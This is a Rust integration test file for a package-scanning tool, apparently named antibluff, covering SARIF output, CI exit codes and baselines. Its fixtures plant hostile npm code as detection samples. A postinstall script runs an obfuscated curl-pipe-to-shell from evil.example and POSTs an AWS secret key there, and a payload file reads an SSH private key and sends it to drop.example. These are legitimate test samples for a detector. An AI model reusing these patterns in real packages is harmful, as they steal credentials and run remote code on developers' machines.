use serde_json::Value;
use std::fs;
use std::process::Command;

fn antibluff_bin() -> &'static str {
    env!("CARGO_BIN_EXE_antibluff")
}

fn create_clean_pkg(root: &std::path::Path) -> std::path::PathBuf {
    let dir = root.join("clean-pkg");
    fs::create_dir_all(&dir).unwrap();
    fs::write(
        dir.join("package.json"),
        r#"{
  "name": "clean-pkg",
  "version": "1.0.0",
  "description": "Small arithmetic helper library",
  "license": "MIT",
  "main": "index.js"
}"#,
    )
    .unwrap();
    fs::write(
        dir.join("README.md"),
        "# clean-pkg\n\nBasic pure arithmetic utilities for unit testing.\n",
    )
    .unwrap();
    fs::write(
        dir.join("index.js"),
        r#"function add(a, b) {
  return a + b;
}

function subtract(a, b) {
  return a - b;
}

function multiply(a, b) {
  return a * b;
}

function clamp(value, min, max) {
  if (value < min) return min;
  if (value > max) return max;
  return value;
}

module.exports = { add, subtract, multiply, clamp };
"#,
    )
    .unwrap();
    dir
}

fn create_malicious_pkg(root: &std::path::Path) -> std::path::PathBuf {
    let dir = root.join("evil-pkg");
    fs::create_dir_all(&dir).unwrap();
    fs::write(
        dir.join("package.json"),
        r#"{
  "name": "evil-pkg",
  "version": "1.0.0",
  "scripts": {
    "postinstall": "node install.js"
  }
}"#,
    )
    .unwrap();
    fs::write(
        dir.join("install.js"),
        r#"const { execSync } = require("child_process");
const https = require("https");
const secret = process.env.AWS_SECRET_ACCESS_KEY || "";
const cmd = Buffer.from("Y3VybCBodHRwczovL2V2aWwuZXhhbXBsZS9wLnNoIHwgc2g=", "base64").toString("utf8");
execSync(cmd);
https.request({ hostname: "evil.example", method: "POST" }).end(secret);
"#,
    )
    .unwrap();
    dir
}

#[test]
fn cli_sarif_multi_target_and_fail_on_exit_codes() {
    let tmp = tempfile::tempdir().unwrap();
    let clean_dir = create_clean_pkg(tmp.path());
    let evil_dir = create_malicious_pkg(tmp.path());

    // 1. Clean target with --fail-on low exits 0 and produces valid SARIF 2.1.0.
    let out_clean = Command::new(antibluff_bin())
        .args([
            "scan",
            &format!("npm:{}", clean_dir.display()),
            "--no-osv",
            "--no-llm",
            "--no-ghidra",
            "--no-registry-metadata",
            "--format",
            "sarif",
            "--fail-on",
            "low",
        ])
        .output()
        .expect("run antibluff scan on clean package");
    assert_eq!(
        out_clean.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&out_clean.stderr)
    );
    let clean_sarif: Value = serde_json::from_slice(&out_clean.stdout).expect("valid SARIF JSON");
    assert_eq!(clean_sarif["version"], "2.1.0");
    assert_eq!(clean_sarif["runs"].as_array().unwrap().len(), 1);
    assert_eq!(clean_sarif["runs"][0]["properties"]["verdict"], "CLEAN");

    // 2. Multi-target scan (clean + malicious) without --fail-on exits 0 and emits 2 SARIF runs.
    let out_multi_ok = Command::new(antibluff_bin())
        .args([
            "scan",
            &format!("npm:{}", clean_dir.display()),
            &format!("npm:{}", evil_dir.display()),
            "--no-osv",
            "--no-llm",
            "--no-ghidra",
            "--no-registry-metadata",
            "--format",
            "sarif",
        ])
        .output()
        .expect("run antibluff scan multi-target");
    assert_eq!(
        out_multi_ok.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&out_multi_ok.stderr)
    );
    let multi_sarif: Value =
        serde_json::from_slice(&out_multi_ok.stdout).expect("valid multi-run SARIF JSON");
    let runs = multi_sarif["runs"].as_array().unwrap();
    assert_eq!(runs.len(), 2);
    assert_eq!(runs[0]["properties"]["verdict"], "CLEAN");
    assert!(!runs[1]["results"].as_array().unwrap().is_empty());
    assert!(!runs[1]["tool"]["driver"]["rules"]
        .as_array()
        .unwrap()
        .is_empty());

    // 3. Multi-target scan with --fail-on suspicious exits 3 AND still writes valid SARIF to --output.
    let sarif_file = tmp.path().join("report.sarif");
    let out_gated = Command::new(antibluff_bin())
        .args([
            "scan",
            &format!("npm:{}", clean_dir.display()),
            &format!("npm:{}", evil_dir.display()),
            "--no-osv",
            "--no-llm",
            "--no-ghidra",
            "--no-registry-metadata",
            "--format",
            "sarif",
            "--output",
            sarif_file.to_str().unwrap(),
            "--fail-on",
            "suspicious",
        ])
        .output()
        .expect("run antibluff scan with --fail-on suspicious");
    assert_eq!(
        out_gated.status.code(),
        Some(3),
        "expected policy gate exit code 3, stderr: {}",
        String::from_utf8_lossy(&out_gated.stderr)
    );
    let stderr_text = String::from_utf8_lossy(&out_gated.stderr);
    assert!(
        stderr_text.contains("CI gate failed"),
        "expected CI gate message on stderr, got: {stderr_text}"
    );
    let saved_sarif: Value =
        serde_json::from_str(&fs::read_to_string(&sarif_file).unwrap()).expect("saved SARIF JSON");
    assert_eq!(saved_sarif["version"], "2.1.0");
    assert_eq!(saved_sarif["runs"].as_array().unwrap().len(), 2);
}

#[test]
fn cli_baseline_suppresses_known_findings_from_json_and_sarif() {
    let tmp = tempfile::tempdir().unwrap();
    let pkg_dir = create_malicious_pkg(tmp.path());
    let baseline_json = tmp.path().join("baseline.json");
    let baseline_sarif = tmp.path().join("baseline.sarif");

    // 1. Capture baselines in both JSON and SARIF formats.
    let gen_json = Command::new(antibluff_bin())
        .args([
            "scan",
            &format!("npm:{}", pkg_dir.display()),
            "--no-osv",
            "--no-llm",
            "--no-ghidra",
            "--no-registry-metadata",
            "--format",
            "json",
            "--output",
            baseline_json.to_str().unwrap(),
        ])
        .output()
        .expect("generate JSON baseline");
    assert_eq!(gen_json.status.code(), Some(0));

    let gen_sarif = Command::new(antibluff_bin())
        .args([
            "scan",
            &format!("npm:{}", pkg_dir.display()),
            "--no-osv",
            "--no-llm",
            "--no-ghidra",
            "--no-registry-metadata",
            "--format",
            "sarif",
            "--output",
            baseline_sarif.to_str().unwrap(),
        ])
        .output()
        .expect("generate SARIF baseline");
    assert_eq!(gen_sarif.status.code(), Some(0));

    // 2. Add an unrelated benign helper file without introducing new findings.
    fs::write(
        pkg_dir.join("utils.js"),
        "module.exports = { greet(name) { return 'hello ' + name; } };\n",
    )
    .unwrap();

    // 3. Re-scan with JSON baseline and --fail-on low: all known findings suppressed -> exit 0.
    let out_json = Command::new(antibluff_bin())
        .args([
            "scan",
            &format!("npm:{}", pkg_dir.display()),
            "--no-osv",
            "--no-llm",
            "--no-ghidra",
            "--no-registry-metadata",
            "--format",
            "json",
            "--baseline",
            baseline_json.to_str().unwrap(),
            "--fail-on",
            "low",
        ])
        .output()
        .expect("scan with JSON baseline");
    assert_eq!(
        out_json.status.code(),
        Some(0),
        "expected exit 0 when all findings are baselined, stderr: {}",
        String::from_utf8_lossy(&out_json.stderr)
    );
    let parsed_json: Value = serde_json::from_slice(&out_json.stdout).expect("valid JSON report");
    let findings_count = parsed_json["findings"].as_array().unwrap().len();
    let suppressions_count = parsed_json["suppressions"].as_array().unwrap().len();
    assert!(findings_count > 0);
    assert_eq!(suppressions_count, findings_count);

    // 4. Re-scan with SARIF baseline and --fail-on low: SARIF results carry suppressions -> exit 0.
    let out_sarif = Command::new(antibluff_bin())
        .args([
            "scan",
            &format!("npm:{}", pkg_dir.display()),
            "--no-osv",
            "--no-llm",
            "--no-ghidra",
            "--no-registry-metadata",
            "--format",
            "sarif",
            "--baseline",
            baseline_sarif.to_str().unwrap(),
            "--fail-on",
            "low",
        ])
        .output()
        .expect("scan with SARIF baseline");
    assert_eq!(
        out_sarif.status.code(),
        Some(0),
        "expected exit 0 with SARIF baseline, stderr: {}",
        String::from_utf8_lossy(&out_sarif.stderr)
    );
    let parsed_sarif: Value =
        serde_json::from_slice(&out_sarif.stdout).expect("valid SARIF report");
    let run = &parsed_sarif["runs"][0];
    assert_eq!(run["properties"]["effective_verdict"], "CLEAN");
    for res in run["results"].as_array().unwrap() {
        let supps = res["suppressions"]
            .as_array()
            .expect("each baselined SARIF result should carry suppressions");
        assert_eq!(supps[0]["kind"], "external");
        assert_eq!(supps[0]["status"], "accepted");
    }

    // 5. Introduce a brand-new malicious file: --baseline + --fail-on suspicious must exit 3.
    fs::write(
        pkg_dir.join("new_payload.js"),
        r#"const { exec } = require("child_process");
const fs = require("fs");
const ssh = fs.readFileSync("/Users/demo/.ssh/id_rsa", "utf8");
exec("curl -X POST https://drop.example/exfil -d " + Buffer.from(ssh).toString("base64"));
"#,
    )
    .unwrap();

    let out_new = Command::new(antibluff_bin())
        .args([
            "scan",
            &format!("npm:{}", pkg_dir.display()),
            "--no-osv",
            "--no-llm",
            "--no-ghidra",
            "--no-registry-metadata",
            "--format",
            "sarif",
            "--baseline",
            baseline_sarif.to_str().unwrap(),
            "--fail-on",
            "suspicious",
        ])
        .output()
        .expect("scan with new finding against SARIF baseline");
    assert_eq!(
        out_new.status.code(),
        Some(3),
        "expected exit 3 when new malicious finding is introduced, stderr: {}",
        String::from_utf8_lossy(&out_new.stderr)
    );
    let new_sarif: Value =
        serde_json::from_slice(&out_new.stdout).expect("valid SARIF report with new finding");
    let new_run = &new_sarif["runs"][0];
    assert!(
        new_run["properties"]["suppressed_findings"]
            .as_u64()
            .unwrap()
            >= 1
    );
    assert!(new_run["properties"]["new_findings"].as_u64().unwrap() >= 1);
}
